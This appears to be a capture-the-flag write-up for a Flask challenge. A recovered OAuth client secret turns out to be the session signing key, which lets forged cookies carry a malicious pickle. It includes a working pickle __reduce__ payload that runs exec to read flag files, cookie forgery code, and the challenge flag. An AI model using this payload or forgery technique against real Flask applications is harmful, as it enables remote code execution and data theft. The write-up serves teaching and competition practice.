---
title: "Pickle Forge"
ctf: "Shellmates CTF"
date: 2026-12-19
category: misc
difficulty: medium
points: 500
flag_format: "shellmates{...}"
author: "H4ds"
---

# Pickle Forge

## Summary

A Flask museum app implements an SSO login whose server-side flow object is
stored in the session as a raw Python pickle. The OAuth `client_secret` embedded
in that pickle is reused as Flask's `SECRET_KEY`, so the signed session cookie
can be forged with a malicious pickle, giving RCE on unpickle.

## Solution

### Step 1: inspect the SSO session

`GET /login?return_url=/` redirects to `/sso/authorize?state=<state>` and sets a
Flask `session` cookie. The cookie payload is only zlib-compressed JSON (the
signature is separate), so it can be read without the key:

```python
part = cookie[1:].split(".")[0]
session = json.loads(zlib.decompress(base64.urlsafe_b64decode(part + "=" * (-len(part) % 4))))
```

It contains `am_sso_flow_<state>: {" b": "<base64>"}`. Decoding the base64 yields
a protocol-4 pickle of `_main_.OAuthFlow` with attributes `client_id`,
`client_secret`, `redirect_uri`, `state`, `return_url`, `metadata`. The value of
`client_secret` is `ashcombe-sso-client-secret-7f3d9a2c`.

### Step 2: recover the signing key

Reusing that secret with Flask's exact serializer parameters
(`salt="cookie-session"`, HMAC key derivation, SHA-1) successfully verifies the
existing cookie:

```python
URLSafeTimedSerializer(
    "ashcombe-sso-client-secret-7f3d9a2c",
    salt="cookie-session",
    serializer=TaggedJSONSerializer(),
    signer_kwargs={"key_derivation": "hmac", "digest_method": "sha1"},
).loads(cookie)
```

So the OAuth client secret doubles as the Flask session key.

### Step 3: forge a pickle and trigger it

Build a pickle whose `__reduce__` calls `builtins.exec` with code that copies
`/flag.txt` into the Flask session, sign a session containing it under
`am_sso_flow_<state>`, and request `/login/callback?code=x&state=<state>`. The
callback unpickles the flow value; the returned error page
(`unexpected oauth flow object: None`) confirms the payload executed, and the
response `Set-Cookie` carries the updated session with the flag.

```python
class RCE:
    def __reduce__(self):
        code = (
            "from flask import session\n"
            "import glob\n"
            "files = glob.glob('/flag*') + glob.glob('/app/**/*flag*', recursive=True)\n"
            "session['leak'] = ' ;; '.join(\n"
            "    p + '=' + open(p, errors='replace').read()[:300] for p in files[:5])\n"
        )
        return (exec, (code,))
```

The full end-to-end script is in [`solve.py`](solve.py) (requires the challenge
instance to be alive).

Observed leak:

```
/flag.txt=shellmates{p1ckl3_f0rg3_d20f67f63178e34ae603ed2d345dfa5f} ;; ENV=[] ;; CWD=/app
```

## Flag

```
shellmates{p1ckl3_f0rg3_d20f67f63178e34ae603ed2d345dfa5f}
```
